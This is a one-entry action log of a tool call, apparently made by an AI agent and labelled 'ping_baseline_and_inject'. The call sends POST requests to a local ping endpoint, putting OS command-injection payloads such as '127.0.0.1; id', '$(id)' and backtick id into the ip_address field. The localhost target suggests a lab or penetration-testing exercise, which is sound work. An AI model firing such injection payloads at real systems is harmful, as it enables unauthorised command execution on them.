# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":5,"method":"POST","timeout":15,"url":"http://127.0.0.1:32835/ping","variables":{"payload":["127.0.0.1","127.0.0.1 \u0026\u0026 id","127.0.0.1; id","$(id)","`id`"]}},"identifier":"ping_baseline_and_inject"}
```

